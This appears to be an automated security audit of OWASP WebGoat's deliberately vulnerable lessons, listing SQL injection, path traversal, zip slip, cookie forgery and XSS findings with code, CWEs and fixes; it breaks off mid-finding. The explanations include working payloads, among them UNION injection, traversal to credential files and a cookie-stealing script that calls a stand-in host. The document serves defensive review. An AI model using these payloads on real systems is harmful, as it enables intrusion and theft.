### [MEDIUM] Password hashes computed with a single fast SHA-256 iteration (no key stretching)
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:31-39`
- **CWE**: CWE-916 (Use of Password Hash With Insufficient Computational Effort)
- **Evidence**:
```java
  protected String genUserHash(String username, String password, String passwordSalt)
      throws Exception {
    MessageDigest md = MessageDigest.getInstance("SHA-256");
    // salting is good, but static & too predictable ... short too for a salt
    String salted = password + passwordSalt + username;
    // md.update(salted.getBytes("UTF-8")); // Change this to "UTF-16" if needed
    byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
    return Base64.getEncoder().encodeToString(hash);
  }
```
- **Explanation**: The user's password is protected only by a single pass of SHA-256 over `password + passwordSalt + username`. SHA-256 is a general-purpose digest, not a password hashing function: on modern GPUs/ASICs billions of candidate passwords can be tested per second, so any captured `userHash` (exposed through the Lombok-generated `getUserHash()` accessor and returned to clients by the missing-access-control endpoint of this lesson) can be cracked in minutes with commodity hardware or instantly with precomputed rainbow tables. The salt is also static, globally reused, short and predictable (as the code comment itself acknowledges), and it is appended *after* the password, so it provides no protection against multi-user precomputation and allows trivial concatenation-ambiguity collisions (e.g. `password="ab", salt="c"` vs `password="a", salt="bc"` produce the same digest input). The correct fix is to use a dedicated password hashing KDF (bcrypt, scrypt, Argon2id, PBKDF2 with a high iteration count) with a per-user random salt stored alongside the hash, and to avoid exposing the derived value at all.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

### [MEDIUM] Hardcoded cryptographic salts embedded in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java:14-15`
- **CWE**: CWE-798
- **Evidence**:
```java
public static final String PASSWORD_SALT_SIMPLE = "DeliberatelyInsecure1234";
public static final String PASSWORD_SALT_ADMIN = "DeliberatelyInsecure1235";
```
- **Explanation**: The password-hashing salts used by this lesson are hardcoded as `public static final` constants and are shipped in the application's source/bytecode, meaning they are known to anyone with access to the repository or the deployed JAR. Because the salts are fixed and reused for every account (a single salt for the "simple" role and a single salt for the "admin" role), an attacker who obtains the password hashes can precompute candidate passwords offline with a shared rainbow table for that salt, and identical passwords across accounts produce identical hash values (enabling correlation of accounts and cross-user cracking of one password for all users). Hardcoding salts also means the salt cannot be rotated without a code change/deployment. Salts should be randomly generated per user at account-creation time and stored alongside the hash, not defined as constants in code.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Missing function-level authorization on user creation endpoint (including the "admin-fix" route)
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:76-94`
- **CWE**: CWE-862 (Missing Authorization)
- **Evidence**:
```java
  @PostMapping(
      path = {"access-control/users", "access-control/users-admin-fix"},
      consumes = "application/json",
      produces = "application/json")
  @ResponseBody
  public User addUser(@RequestBody User newUser) {
    try {
      userRepository.save(newUser);
      return newUser;
    } catch (Exception ex) {
      log.error("Error creating new User", ex);
      return null;
    }
```
- **Explanation**: The `usersFixed` GET handler (line 65-74) correctly resolves the `@CurrentUsername` and rejects non-admins with `403 FORBIDDEN`, but the write endpoint that is supposed to be the "fixed" variant (`access-control/users-admin-fix`) performs **no** authorization check at all. Any authenticated (or even unauthenticated, depending on the filter chain) user can `POST` a JSON body to `/access-control/users-admin-fix` and have an arbitrary account persisted by `userRepository.save(newUser)`. Because the request body is bound directly to the `User` entity, an attacker can also submit administrative attributes (e.g. `admin: true`/`role: ADMIN`) if such fields are part of the entity, escalating to a full administrator account (CWE-915 mass assignment / privilege escalation). The endpoint also echoes the created entity back, confirming the write. The fix is to inject `@CurrentUsername` and enforce `currentUser.isAdmin()` before saving, mirroring the check in `usersFixed`.

### [MEDIUM] Unrestricted disclosure of all user records and password material to any user
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:50-59`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```java
  @GetMapping(
      path = {"access-control/users"},
      consumes = "application/json")
  @ResponseBody
  public ResponseEntity<List<DisplayUser>> usersService() {
    return ResponseEntity.ok(
        userRepository.findAllUsers().stream()
            .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
            .collect(Collectors.toList()));
  }
```
- **Explanation**: This JSON endpoint returns every user in the repository, with each `DisplayUser` constructed using the `PASSWORD_SALT_SIMPLE` salt, i.e. it renders the password/hash material for all accounts. There is no ownership or role check, so any low-privileged user (or an unauthenticated caller if the route is not behind an authentication filter) can enumerate all accounts and their credential derivations, enabling offline cracking of weak passwords and credential stuffing against other services. The same issue exists in the server-rendered `listUsers()` view (lines 33-48), which dumps all users into the model for every caller. Access to user listings and credential material should be restricted to administrators.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [MEDIUM] Open redirect via unvalidated user-controlled redirect target
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:21`
- **CWE**: CWE-601
- **Evidence**:
```java
    @GetMapping("/OpenRedirect/realRedirect")
    public ModelAndView real(@RequestParam("url") String url) {
      // Intentionally vulnerable: no validation
      return new ModelAndView("redirect:" + url);
    }
```
- **Explanation**: The `url` request parameter is concatenated directly into the `ModelAndView` view name with the `redirect:` prefix, and Spring MVC's `UrlBasedViewResolver` will issue an HTTP 302 to whatever URL the attacker supplies. A request such as `GET /OpenRedirect/realRedirect?url=https://evil.example/phish` causes the server to respond with `Location: https://evil.example/phish`. Because the redirect originates from a trusted domain, victims and automated link filters trust it, enabling phishing/credential-harvesting and OAuth token theft flows. No allow-list, scheme check, or same-origin restriction is applied to the parameter, so any absolute or protocol-relative (`//evil.example`) destination is accepted. Additionally, since the value is used as a view name, characters such as `;` or path segments could alter the resolved target. The fix is to validate the parameter against a strict allow-list of permitted relative paths (or resolve and verify the host is same-origin) before constructing the redirect view.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

### [MEDIUM] Path traversal via unvalidated `fullName` parameter forwarded to file write
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java:41`
- **CWE**: CWE-22
- **Evidence**:
```java
    @PostMapping(
        value = "/PathTraversal/profile-upload",
        consumes = ALL_VALUE,
        produces = APPLICATION_JSON_VALUE)
    @ResponseBody
    public AttackResult uploadFileHandler(
        @RequestParam("uploadedFile") MultipartFile file,
        @RequestParam(value = "fullName", required = false) String fullName,
        @CurrentUsername String username) {
      return super.execute(file, fullName, username);
    }
```
- **Explanation**: The controller accepts the attacker-controlled `fullName` request parameter and passes it straight into `ProfileUploadBase.execute(...)`, which uses it to build the target path for the uploaded file. No canonicalization, allow-listing, or rejection of `..`/absolute-path sequences is performed at this entry point, so a request such as `POST /PathTraversal/profile-upload` with `fullName=../../../../../../tmp/evil.jsp` (or an absolute path, or URL-encoded traversal sequences) allows the uploaded content to be written outside the intended per-user upload directory. The subsequent `GET /PathTraversal/profile-picture` endpoint then serves files from that directory, so an attacker can both plant and retrieve arbitrary files within the web root, leading to remote code execution if a JSP/HTML/script payload is written into a served location. The fix is to sanitize/canonicalize the filename (strip directory components, reject `..`, and resolve the final path and verify it stays under the intended base directory) before it is used for the file write.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [HIGH] Unrestricted file upload path traversal allows arbitrary file write
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51`
- **CWE**: CWE-22
- **Evidence**:
```java
      try {
        var uploadedFile = new File(uploadDirectory, fullName);
        uploadedFile.createNewFile();
        FileCopyUtils.copy(file.getBytes(), uploadedFile);

        if (attemptWasMade(uploadDirectory, uploadedFile)) {
          return solvedIt(uploadedFile);
        }
```
- **Explanation**: `fullName` is taken directly from the client-supplied multipart part/parameter and is concatenated into a `File` path with no sanitization (no `FilenameUtils.getName()`, no canonical-path containment check before the write). Because `new File(parent, child)` also honours an absolute `child`, an attacker can supply a value such as `../../../../home/user/.ssh/authorized_keys`, `../../../tmp/evil.jsp`, or an absolute path like `/etc/cron.d/job`, and the uploaded content is written to that location with the privileges of the application process. The traversal check (`attemptWasMade`/`solvedIt`) runs *after* the file has already been created and populated, so it only reports the success/failure of the exercise — it never prevents the out-of-directory write. Impact: arbitrary file overwrite/creation, leading to remote code execution (web shell, cron job, SSH key injection, overwriting application configuration/classes) or privilege escalation. The fix is to derive the target name from `FilenameUtils.getName(fullName)` and verify that the canonical path of the resolved file is a direct child of the canonical upload directory *before* writing.

### [MEDIUM] Unsanitized username used to build filesystem paths (recursive delete and arbitrary file read)
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:70`
- **CWE**: CWE-22
- **Evidence**:
```java
  protected File cleanupAndCreateDirectoryForUser(String username) {
    var uploadDirectory = new File(this.webGoatHomeDirectory, "/PathTraversal/" + username);
    if (uploadDirectory.exists()) {
      FileSystemUtils.deleteRecursively(uploadDirectory);
    }
    Files.createDirectories(uploadDirectory.toPath());
    return uploadDirectory;
  }
```
and
```java
  protected byte[] getProfilePictureAsBase64(String username) {
    var profilePictureDirectory = new File(this.webGoatHomeDirectory, "/PathTraversal/" + username);
    var profileDirectoryFiles = profilePictureDirectory.listFiles();
```
- **Explanation**: The username is concatenated into a filesystem path without validation. If a username can contain path separators or `..` sequences (e.g. via the registration/profile endpoints that set the display name, or if the value is ever propagated from an unvalidated request parameter), `new File(home, "/PathTraversal/" + username)` escapes the intended base directory. Consequences: (a) `FileSystemUtils.deleteRecursively(uploadDirectory)` will recursively delete an arbitrary directory tree chosen by the attacker — destructive denial of service/data loss; (b) `getProfilePictureAsBase64` will list and read files from an attacker-chosen directory and return their contents base64-encoded to the caller — arbitrary file read / information disclosure. Additionally, in `getProfilePictureAsBase64` the extension filter (`jpg`, `png`) is applied to a *different* file than the one actually read (`profileDirectoryFiles[0]`), so the intended content-type restriction is bypassed and non-image file content is returned to the client. The username should be validated (e.g. restricted to `[A-Za-z0-9._-]`) and the resolved canonical path should be asserted to remain under the WebGoat home directory.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [HIGH] Incomplete blacklist sanitization of path traversal sequence allows directory escape
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22
- **Evidence**:
```java
    return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The only protection applied to the user-supplied `fullNameFix` parameter is a single, non-recursive string replacement of the literal substring `../`. This is a classic blacklist bypass:

  1. **Nested-sequence bypass:** the payload `....//` contains the substring `../` starting at index 2, so `replace("../", "")` turns `....//` into `../` — the traversal sequence survives sanitization and the resulting path escapes the intended upload directory.
  2. **Alternative separators:** `..\\` (Windows) or mixed forms such as `..%c0%af`/`.%2e/` style encodings, or sequences like `..././` are not removed, so the traversal token reaches the filesystem API.
  3. **Absolute paths:** if the base class resolves the name against a directory, an absolute value such as `/tmp/evil.jsp` or `C:\Windows\Temp\evil.jsp` is not rejected at all, and `Path.resolve()` with an absolute argument discards the base directory entirely, writing the attacker-controlled upload outside the intended location.

  Because the attacker fully controls both the destination path and the file content (a multipart upload), the result is an arbitrary file write anywhere the application process can write (e.g. web-accessible directories, startup scripts, cron/config files), which typically escalates to remote code execution. The correct fix is to derive the target name from a trusted value (e.g. a server-generated filename), canonicalize the resolved path (`Path.normalize()` / `toRealPath()`), and verify it is still inside the intended base directory before writing — not to filter traversal strings textually.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path Traversal via URL-encoding bypass of the query-string filter
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:93`
- **CWE**: CWE-22
- **Evidence**:
```java
    var queryParams = request.getQueryString();
    if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
      return ResponseEntity.badRequest()
          .body("Illegal characters are not allowed in the query params");
    }
    try {
      var id = request.getParameter("id");
      var catPicture =
          new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");

      if (catPicture.getName().toLowerCase().contains("path-traversal-secret.jpg")) {
        return ResponseEntity.ok()
            .contentType(MediaType.parseMediaType(MediaType.IMAGE_JPEG_VALUE))
            .body(FileCopyUtils.copyToByteArray(catPicture));
      }
```
- **Explanation**: The only protection against traversal is a naive substring check on the *raw, undecoded* query string. It looks for the literal `..` and `/`, but percent-encoded sequences such as `%2e%2e` (for `..`) and `%2f` (for `/`) do not match either literal. The servlet container, however, decodes the parameter before `request.getParameter("id")` returns it. A request such as:

  `GET /PathTraversal/random-picture?id=%2e%2e%2f%2e%2e%2fpath-traversal-secret`

  passes the filter (the raw query string contains neither `..` nor `/`), yet `id` decodes to `../../path-traversal-secret`, so `new File(catPicturesDirectory, id + ".jpg")` resolves to `<webgoat-home>/path-traversal-secret.jpg` (the file written at line 71-73). The `getName()` check on line 103 only inspects the *file name*, not the resolved path, so the guard is satisfied and the file content is streamed back to the attacker. The same trick (e.g. `?id=%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd`) allows reading any file that exists with a `.jpg` suffix anywhere the application process can read, and the `exists()` branch (line 108-113) returns the base64-encoded content of any such file. Impact: arbitrary file read outside the intended picture directory, disclosure of secrets/configuration files.

### [MEDIUM] Directory listing disclosure on non-existent picture
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:114`
- **CWE**: CWE-200
- **Evidence**:
```java
        return ResponseEntity.status(HttpStatus.NOT_FOUND)
            .location(new URI("/PathTraversal/random-picture?id=" + catPicture.getName()))
            .body(
                StringUtils.arrayToCommaDelimitedString(catPicture.getParentFile().listFiles())
                    .getBytes());
```
- **Explanation**: When the requested picture does not exist, the handler returns the full list of files in the parent directory of the resolved path as the response body. By supplying a traversal `id` that points at a non-existent file inside a sensitive directory, an unauthenticated-to-the-endpoint (but session-authenticated) attacker can enumerate the contents of arbitrary directories readable by the application (e.g. the WebGoat home directory, configuration folders), aiding further exploitation such as the traversal above. Note also that `listFiles()` may return `null`, which would throw an unhandled `NullPointerException` (error-based information leak / DoS noise) — the response is not sanitized in any way.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [HIGH] Zip Slip: unvalidated zip entry names allow writing files outside the extraction directory
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79-81`
- **CWE**: CWE-22
- **Evidence**:
```java
        while (entries.hasMoreElements()) {
          ZipEntry e = entries.nextElement();
          File f = new File(tmpZipDirectory.toFile(), e.getName());
          InputStream is = zip.getInputStream(e);
          Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
        }
```
- **Explanation**: The entry name (`e.getName()`) is used verbatim to build the destination path and is never canonicalized nor checked to stay within `tmpZipDirectory`. A malicious archive can contain an entry named `../../../../home/user/.ssh/authorized_keys` or `../../../etc/cron.d/evil`, so `new File(tmpZipDirectory.toFile(), e.getName())` resolves outside the intended extraction folder and `Files.copy(..., REPLACE_EXISTING)` writes attacker-controlled content there with the privileges of the server process. This gives arbitrary file write (e.g. overwriting the user's profile picture to solve the assignment, but equally overwriting application configuration, SSH keys, cron jobs, or webapp files), leading to remote code execution. The fix is to resolve the target against the base directory and verify `target.normalize().startsWith(baseDir)` before copying (or use a library that enforces this).

### [LOW] Path traversal via attacker-controlled upload filename
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:72-73`
- **CWE**: CWE-22
- **Evidence**:
```java
        var uploadedZipFile = tmpZipDirectory.resolve(file.getOriginalFilename());
        FileCopyUtils.copy(file.getBytes(), uploadedZipFile.toFile());
```
- **Explanation**: `file.getOriginalFilename()` is client-supplied and is not sanitized; a name such as `../../../../tmp/evil.zip` (it only has to end in `.zip`) makes `Path.resolve` produce a location outside the freshly created temporary directory, so the uploaded archive is written to an arbitrary path. Impact is limited because the content is the attacker's own upload, but it still allows placing/stomping files anywhere the process can write (overwriting existing files with `FileCopyUtils.copy`). The filename should be reduced to its basename (e.g. `Paths.get(name).getFileName()`) before use.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [HIGH] Authentication bypass — session/auth cookie is unsigned and trivially forgeable
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:73`
- **CWE**: CWE-565 (Reliance on Cookies without Validation and Integrity Checking) / CWE-345 (Insufficient Verification of Data Authenticity)
- **Evidence**:
```java
        String newCookieValue = EncDec.encode(lowerCasedUsername);
        Cookie newCookie = new Cookie(COOKIE_NAME, newCookieValue);
        newCookie.setPath("/WebGoat");
        newCookie.setSecure(true);
        response.addCookie(newCookie);
```
```java
      cookieUsername = EncDec.decode(cookieValue).toLowerCase();
      ...
      if (users.containsKey(cookieUsername)) {
        if (cookieUsername.equals(ATTACK_USERNAME)) {
          return success(this).build();
```
- **Explanation**: The `spoof_auth` cookie carries only a reversible encoding (`EncDec.encode`/`decode`, i.e. plain Base64) of the username. There is no server-side session identifier, no HMAC/signature, no nonce and no server-side state tied to the cookie. Anyone can craft `spoof_auth=<base64("tom")>` and send it to `/SpoofCookie/login`; `cookieLoginFlow()` decodes it, finds `tom` in the `users` map and returns `success(...)`, i.e. full authentication as the privileged `tom` account without knowing `apasswordfortom`. The `Secure` flag only prevents transport-layer interception and provides no integrity guarantee. The fix is to issue a random, server-side-validated session token (or at minimum an HMAC-signed token with an expiry) instead of an attacker-derivable value.

### [LOW] Authentication cookie missing `HttpOnly` flag
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:74`
- **CWE**: CWE-1004 (Sensitive Cookie Without 'HttpOnly' Flag)
- **Evidence**:
```java
        Cookie newCookie = new Cookie(COOKIE_NAME, newCookieValue);
        newCookie.setPath("/WebGoat");
        newCookie.setSecure(true);
```
- **Explanation**: The auth cookie is created without `setHttpOnly(true)`, so it is readable by client-side JavaScript. Any XSS or injected script in the origin (or a browser extension) can exfiltrate `document.cookie` and replay it to impersonate the user. Combined with the forgeability above, the cookie value should also be marked `HttpOnly` (and `SameSite`).

### [LOW] Hardcoded credentials stored in source
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:37`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```java
    private static final Map<String, String> users =
        Map.of("webgoat", "webgoat", "admin", "admin", ATTACK_USERNAME, "apasswordfortom");
```
- **Explanation**: Usernames and plaintext passwords are embedded in the compiled artifact, so anyone with access to the JAR/source (or the public repository) learns the credential set, including the privileged `tom` account. Credentials should be sourced from a protected store/environment configuration rather than hardcoded.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [MEDIUM] Reversible encoding without any integrity/MAC allows cookie value forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20`
- **CWE**: CWE-345 (Insufficient Verification of Data Authenticity) / CWE-327 (Use of a Broken or Risky Cryptographic Algorithm)
- **Evidence**:
```java
  public static String encode(final String value) {
    if (value == null) {
      return null;
    }

    String encoded = value.toLowerCase() + SALT;
    encoded = revert(encoded);
    encoded = hexEncode(encoded);
    return base64Encode(encoded);
  }

  public static String decode(final String encodedValue) throws IllegalArgumentException {
    if (encodedValue == null) {
      return null;
    }

    String decoded = base64Decode(encodedValue);
    decoded = hexDecode(decoded);
    decoded = revert(decoded);
    return decoded.substring(0, decoded.length() - SALT.length());
  }
```
- **Explanation**: The "protection" applied to the cookie value is only Base64 + hex + string reversal, all of which are fully reversible with no secret key and no integrity check (no HMAC/signature). An attacker who obtains or guesses the cookie format can decode it, modify the plaintext (e.g. change the user/role/admin flag), re-encode it with the identical public algorithm, and send it back. The server trusts the decoded value, so the client fully controls the authenticated identity/privilege attribute — a classic spoofing / privilege-escalation flaw. The `SALT` does not help: it is not a secret (it is embedded in the cookie itself and is trivially recovered by decoding), and it is regenerated on every JVM restart, so it provides neither confidentiality nor authenticity. Additionally `value.toLowerCase()` silently destroys case-distinguishing data, so distinct values can collide into the same encoded output. Any value that is used for authentication/authorization decisions must be signed (e.g. HMAC-SHA256 with a server-side key) or stored server-side in a session; reversible encoding alone is never sufficient.

### [LOW] Unvalidated input causes unhandled exception (denial of service) during decode
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:39`
- **CWE**: CWE-20 (Improper Input Validation)
- **Evidence**:
```java
    return decoded.substring(0, decoded.length() - SALT.length());
```
- **Explanation**: `decode()` accepts arbitrary attacker-supplied cookie data. If the decoded string is shorter than `SALT.length()` (e.g. a truncated or crafted cookie), `decoded.length() - SALT.length()` becomes negative and `substring` throws `StringIndexOutOfBoundsException`; malformed hex likewise makes `Hex.decode` throw `IllegalArgumentException`. Since the value comes straight from the HTTP request, a client can trigger an unhandled runtime exception in the request-processing path, aborting the request (and, depending on the error handling, surfacing a stack trace). The method should validate the length/format of the decoded payload and return a controlled failure instead of throwing unchecked exceptions.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [HIGH] SQL Injection via string concatenation of untrusted input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```java
query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";

return executeSqlInjection(connection, query, usedUnion);
```
```java
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `userid_6a` request parameter is taken directly from the HTTP request (`@RequestParam`) and concatenated into a SQL statement that is then executed with `Statement.executeQuery()`. No parameterization, escaping, or allow-listing is applied, so a single quote breaks out of the literal. The comment on lines 46–47 confirms the working payload (`Smith' union select userid,user_name,password,cookie,cookie,cookie,userid from user_system_data --`), which lets an attacker read arbitrary rows/columns of the application database (passwords, cookies, session tokens) via UNION-based extraction, and can also be used for blind/boolean/time-based injection or stacked statements depending on the driver. The `unionQueryChecker` regex on line 65 is only a lesson-scoring heuristic and provides no protection: it can be trivially bypassed (e.g. `UN/**/ION`, `uNiOn` with newlines, or subqueries/`OR`/`AND` boolean injection which the checker does not detect at all), and it does not alter how the query is built.

### [MEDIUM] Reflected XSS through echoed SQL query / error messages
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:59`
- **CWE**: CWE-79
- **Evidence**:
```java
return failed(this)
    .output(this.getClass().getName() + " : " + e.getMessage() + YOUR_QUERY_WAS + query)
    .build();
```
```java
return failed(this).output(sqle.getMessage() + YOUR_QUERY_WAS + query).build();
```
```java
return failed(this).output(output.toString() + YOUR_QUERY_WAS + query).build();
```
- **Explanation**: The raw, attacker-controlled `accountName` value is embedded verbatim into the `output` payload of the `AttackResult`, which is rendered back into the lesson page as HTML. A payload such as `<script>fetch('//evil/?c='+document.cookie)</script>` submitted as `userid_6a` is reflected into the response body without any encoding or sanitization, allowing script execution in the victim's browser session (session/cookie theft, CSRF-token exfiltration). The same reflection occurs on the success path at line 112 (`" Your query was: " + query`).

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [HIGH] SQL Injection via string concatenation of user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
...
Statement statement =
    connection.createStatement(
        ResultSet.TYPE_SCROLL_INSENSITIVE, ResultSet.CONCUR_READ_ONLY);
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `action_string` request parameter is concatenated directly into the SQL statement and executed with `Statement.executeQuery()` — no `PreparedStatement`, no parameter binding, no validation/escaping. An attacker can terminate the `LIKE` literal and append arbitrary SQL, e.g. `action_string = ' UNION SELECT table_name, null FROM information_schema.tables --`, or `' OR '1'='1`, or `'; DROP TABLE access_log; --`. This allows reading arbitrary database contents (credential tables, other users' data) and modifying/deleting data, depending on the DB user's privileges. The query results are also echoed back into the response output (`SqlInjectionLesson8.generateTable(results)`), so extracted data is directly exfiltrated to the attacker.

### [MEDIUM] Reflected XSS through unescaped SQL error message
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:79`
- **CWE**: CWE-79
- **Evidence**:
```java
return failed(this)
    .output(
        "<span class='feedback-negative'>"
            + e.getMessage()
            + "</span><br>"
            + output.toString())
    .build();
```
and
```java
return failed(this)
    .output("<span class='feedback-negative'>" + e.getMessage() + "</span>")
    .build();
```
- **Explanation**: `e.getMessage()` from the JDBC driver typically embeds the offending SQL statement, which contains the attacker-controlled `action` parameter verbatim. That message is concatenated into an HTML string and returned as the assignment output, which is rendered as HTML by the client. Submitting a payload such as `action_string = <script>alert(document.cookie)</script>` (or an invalid-syntax payload that forces an exception) causes the script to be reflected unescaped into the response body, resulting in reflected XSS in the victim's browser session — enabling session hijacking/CSRF-token theft or phishing within the application origin. The same pattern occurs in the generic `catch (Exception e)` block at line 91.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [HIGH] SQL Injection via string concatenation of `userid` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
...
PreparedStatement query =
    connection.prepareStatement(
        queryString, ResultSet.TYPE_SCROLL_INSENSITIVE, ResultSet.CONCUR_READ_ONLY);
...
query.setInt(1, count);
...
ResultSet results = query.executeQuery();
```
- **Explanation**: The `userid` request parameter is concatenated directly into the SQL statement text, while only `login_count` is bound as a parameter. The `PreparedStatement` gives a false sense of safety because the malicious text is already part of the statement string. An attacker can POST `userid=0 UNION SELECT ...` or `userid=0 OR 1=1 --` to manipulate the query, read arbitrary rows from the database (the result set is rendered back to the client via `writeTable`), and, depending on the DBMS/driver, run stacked or time-based blind injection. The lesson even confirms the impact by treating "more than one user returned" as success. Note: in the WebGoat training context this is the intentional teaching goal of the assignment, but the pattern is a genuine SQL injection in the code as written.

### [MEDIUM] Reflected XSS via unescaped request parameters echoed into HTML output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:57`
- **CWE**: CWE-79
- **Evidence**:
```java
return failed(this)
    .output(
        "Could not parse: "
            + login_count
            + " to a number"
            + "<br> Your query was: "
            + queryString.replace("?", login_count))
    .build();
```
and
```java
.output(
    output.toString()
        + "<br> Your query was: "
        + queryString.replace("?", login_count))
```
- **Explanation**: The raw `login_count` and `userid` values are embedded into an HTML response body without any HTML encoding/escaping. A request such as `POST /SqlInjection/assignment5b` with `login_count=<script>alert(document.cookie)</script>` and `userid=1` triggers the parse-failure branch and reflects the payload verbatim into the returned markup, which the browser executes in the application's origin. This allows session/cookie theft and arbitrary actions performed as the victim. The same reflection occurs in the success/failure/no-results branches (lines 82, 90, 97, 104, 114).

### [LOW] Database error message disclosure to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:104`
- **CWE**: CWE-209
- **Evidence**:
```java
return failed(this)
    .output(
        sqle.getMessage() + "<br> Your query was: " + queryString.replace("?", login_count))
    .build();
```
- **Explanation**: Raw JDBC exception messages (which typically include the driver name, DBMS product/version, and the offending SQL fragment) are returned to the client. Combined with the injectable `userid` parameter, this gives an attacker detailed feedback for error-based SQL injection and reveals internal stack/driver information useful for further attacks.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [HIGH] SQL Injection via string concatenation in employee lookup query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
      String query =
          "SELECT * FROM employees WHERE last_name = '"
              + name
              + "' AND auth_tan = '"
              + auth_tan
              + "'";
...
          Statement statement =
              connection.createStatement(
                  ResultSet.TYPE_SCROLL_INSENSITIVE, ResultSet.CONCUR_UPDATABLE);
          log(connection, query);
          ResultSet results = statement.executeQuery(query);
```
- **Explanation**: Both `name` and `auth_tan` are attacker-controlled request parameters (`@RequestParam`) that are concatenated directly into a SQL statement executed with `Statement.executeQuery()`. No `PreparedStatement`/parameter binding is used. An attacker can break out of the quoted literal, e.g. `name = 'x' OR '1'='1' -- ` or `auth_tan = ' OR 1=1 --`, to bypass the `auth_tan` check and dump arbitrary rows from the `employees` table (the lesson itself confirms success when more than one row is returned). Because the same connection is used with a scrollable/updatable result set, further manipulation (e.g. `UNION SELECT` to read other tables/columns such as credentials) is possible, leading to unauthorized data disclosure.

### [HIGH] Second-order SQL Injection in audit-log INSERT statement
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:137`
- **CWE**: CWE-89
- **Evidence**:
```java
    String logQuery =
        "INSERT INTO access_log (time, action) VALUES ('" + time + "', '" + action + "')";

    try {
      Statement statement = connection.createStatement(TYPE_SCROLL_SENSITIVE, CONCUR_UPDATABLE);
      statement.executeUpdate(logQuery);
```
